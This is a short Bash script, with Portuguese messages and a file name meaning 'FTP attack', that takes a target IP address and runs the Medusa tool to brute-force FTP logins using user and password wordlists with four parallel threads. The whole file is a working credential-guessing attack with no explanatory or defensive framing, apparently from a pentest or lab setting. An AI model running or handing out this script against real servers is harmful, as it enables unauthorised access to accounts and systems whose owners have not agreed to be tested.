#!/bin/bash
ALVO=$1
if [ -z "$ALVO" ]; then
    echo "Uso: ./ataque_ftp.sh <IP_DO_ALVO>"
    exit 1
fi
medusa -h "$ALVO" -U ../wordlists/usuarios.txt -P ../wordlists/senhas.txt -M ftp -t 4
